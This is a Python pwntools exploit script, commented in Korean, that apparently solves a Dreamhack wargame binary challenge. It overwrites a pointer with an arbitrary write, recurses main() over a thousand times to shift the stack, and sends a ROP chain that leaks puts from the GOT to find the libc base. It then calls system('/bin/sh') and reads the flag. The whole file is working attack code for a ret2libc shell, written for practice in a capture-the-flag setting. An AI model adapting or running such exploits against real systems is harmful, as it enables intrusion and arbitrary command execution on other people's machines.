from pwn import *
import sys, time

context.arch = "amd64"
context.log_level = "error"   # 재시도 중에는 조용히
context.timeout = 15          # 응답 없으면 영원히 멈추지 말고 15초 뒤 예외

HOST, PORT = "host3.dreamhack.games", 13219

e = ELF("./prob")
libc = ELF("./libc.so.6")

pop_rdi = 0x40129B   # pop rdi ; nop ; pop rbp ; ret
ret_gadget = 0x40101A
OFFSET = 40          # buffer(32) + saved rbp(8)
DEPTH = 1050         # main() 재귀 깊이 (최소 ~1010 + 여유)


def try_connect_and_gate():
    """
    임의 쓰기(8바이트 중 6바이트만 우리가 정함, 나머지 2바이트는 스택 쓰레기값)가
    safe 포인터를 main()으로 정확히 덮었는지 '싸게' 확인한다.
    쓰레기값이 0이 아니면 포인터가 깨져서 재귀 첫 호출에서 즉시 죽는다.
    죽으면 바로 버리고 새 연결로 재시도 (비싼 재귀 루프 전에 거른다).
    """
    try:
        p = remote(HOST, PORT)
        p.sendafter(b"> ", b"Decision2Solve" + b"\x00" * 2)
        p.send(p64(0x404010))
        p.send(p64(e.sym["main"])[:6])
        p.sendafter(b"> ", b"1\n")
        # 재귀가 살아있는지: main()이 다시 시작되면 게이트 프롬프트가 와야 한다
        p.recvuntil(b"> ", timeout=5)
        return p
    except (EOFError, PwnlibException):
        try:
            p.close()
        except Exception:
            pass
        return None


p = None
for attempt in range(30):
    log.info(f"[*] gate attempt {attempt+1}")
    p = try_connect_and_gate()
    if p is not None:
        break
else:
    log.error("30번 시도 모두 실패")
    sys.exit(1)

context.log_level = "info"
log.success(f"gate ok after {attempt+1} attempt(s)")

try:
    # --- 재귀로 스택을 깊게 만든다 ----------------------------------------
    for i in range(DEPTH - 1):
        p.sendafter(b"> ", b"B" * 16)
        p.sendafter(b"> ", b"1\n")
        if (i + 1) % 100 == 0:
            log.info(f"recursion {i+1}/{DEPTH-1}")

    # --- 가장 깊은 main()에서 2를 골라 진짜 unsafe_func 호출 ----------------
    p.sendafter(b"> ", b"B" * 16)
    p.sendafter(b"> ", b"2\n")

    rop  = b"A" * OFFSET
    rop += p64(pop_rdi) + p64(e.got["puts"]) + p64(0)
    rop += p64(e.plt["puts"])
    rop += p64(ret_gadget)
    rop += p64(e.sym["main"])
    p.send(rop.ljust(0x10000, b"A"))

    leak = u64(p.recv(numb=6, timeout=15).ljust(8, b"\x00"))
    libc.address = leak - libc.sym["puts"]
    log.success(f"puts leak = {hex(leak)}")
    log.success(f"libc base = {hex(libc.address)}")

    # --- system("/bin/sh") -----------------------------------------------
    p.sendafter(b"> ", b"B" * 16)
    p.sendafter(b"> ", b"2\n")

    binsh = next(libc.search(b"/bin/sh"))
    rop2  = b"A" * OFFSET
    rop2 += p64(pop_rdi) + p64(binsh) + p64(0)
    rop2 += p64(libc.sym["system"])
    p.send(rop2.ljust(0x10000, b"A"))

    time.sleep(1)
    p.sendline(b"id")
    time.sleep(1)
    print("[id]  ", p.recv(timeout=5).decode(errors="replace"))

    p.sendline(b"cat flag")
    time.sleep(1)
    print("[flag]", p.recv(timeout=5).decode(errors="replace"))
except (EOFError, PwnlibException) as ex:
    log.error(f"중간에 실패: {ex!r}")
finally:
    p.close()
